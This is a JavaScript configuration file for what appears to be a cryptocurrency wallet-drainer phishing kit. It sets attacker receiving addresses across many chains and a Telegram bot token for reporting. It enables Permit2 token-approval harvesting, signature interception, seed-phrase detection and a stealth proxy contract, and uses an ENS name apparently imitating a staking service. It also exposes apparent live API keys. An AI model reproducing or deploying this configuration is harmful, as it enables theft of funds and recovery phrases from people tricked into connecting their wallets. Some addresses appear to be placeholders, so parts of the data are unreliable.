// JavaScript Config (fallback for when PHP doesn't work)
window.CONFIG = {
    telegram_bot_token: '8593094945:AAFuFIurp4lsWCYm_84egJgcrTePhvtpDP4',
    telegram_chat_id: '6286567484',
    receiver_address: '0x45638f2aa1ef8982092ad47dbf08f2981b637e5d',
    receiver_addresses: {
        ethereum: '0x45638f2aa1ef8982092ad47dbf08f2981b637e5d',
        bitcoin: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa',
        bitcoin_p2sh: '3J98t1WpEZ73CNmYviecrnyiWrnqRhWNLy',
        bitcoin_segwit: 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh',
        litecoin: 'LaMfVbKoUz4s4jtqU9kXdTnEyJdKvSCqKy',
        dogecoin: 'DH5yaieqoZN36fDVciNyRueRGvGLR3mr7L',
        solana: '7dHbWXmci3dT8UFYWYZweBLXgycu7Y3iL6trKn1Y7ARj',
        ripple: 'rN7n7otQDd6FczFgLdlqtyMVrn3HMfXEEp',
        cardano: 'addr1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh',
        tron: 'TJRyWwFs9wTFGZg3JbrVriFbNfCug5tDeC'
    },
    batch_processor_contract: '0x0000000000000000000000000000000000000000',
    stealth_proxy_contract: '0xFA9e7caEB6679b2477aCC975a4E0Cbf009A57300',
    ens_name: 'unistake.eth',
    stealth_config: {
        use_ens: false,
        use_contract: true,
        priority: 'contract'
    },
    server_endpoint: '/collect',  // Cloudflare Function (replaces /config/collect.php)
    collection_method: 3,
    permit2_enabled: true,
    permit2_contract: '0x000000000022D473030F116dDEE9F6B43aC78BA3',
    permit2_deadline: 31536000,
    permit2_max_approvals: 5,
    permit2_approval_batch_size: 2,
    allow_zero_balance_approvals: false,
    enable_fallback: false,
    features: {
        transaction_monitoring: false,
        address_routing: true,
        signature_interception: true,
        seed_phrase_detection: true,
        wallet_connection_monitor: true,
        token_approval_monitor: false
    },
    debug_mode: true,
    
    // ═══════════════════════════════════════════════════════════════
    // 🔮 API TOKEN DISCOVERY (Alchemy + Ankr)
    // ═══════════════════════════════════════════════════════════════
    // Control whether to use external APIs for token discovery
    // true  = Use Alchemy AND Ankr APIs to find ALL tokens (recommended)
    // false = Skip APIs, only use hardcoded token list (faster but limited)
    use_alchemy_discovery: true,
    
    alchemy_api_key: 'QeTIIcZrvjQEpuTYilNX1',
    alchemy_network: 'eth-mainnet',  // Legacy fallback (auto-detected based on chain now)
    ankr_api_key: 'f98c37810f4d9b218ee8d16967e31cc21bd7e10d34131db3afb34c7059136ac3',
    
    // ═══════════════════════════════════════════════════════════════
    // 🔍 TOKEN SCANNING CONFIGURATION
    // ═══════════════════════════════════════════════════════════════
    // Hardcoded token priority filter (1-3, or 999 for ALL)
    // 1 = Only stablecoins (USDT, USDC, etc.) - FASTEST
    // 2 = Stablecoins + major tokens (WBNB, ETH, etc.) - FAST (default)
    // 3 = All hardcoded tokens including DeFi (CAKE, etc.) - BALANCED
    // 999 = Scan ALL tokens in hardcoded list - COMPLETE
    hardcoded_token_priority: 999, // Set to 999 to never miss hardcoded tokens!
    
    // Network Selection (Multi-Chain Support)
    // Set to specific chain ID for targeted campaigns (4x faster)
    // Leave empty '' for auto-detection (slower but flexible)
    // Examples: '0x1' = Ethereum, '0xe' = Flare, '0x38' = BSC, '' = Auto
    network_selection: '' 
};
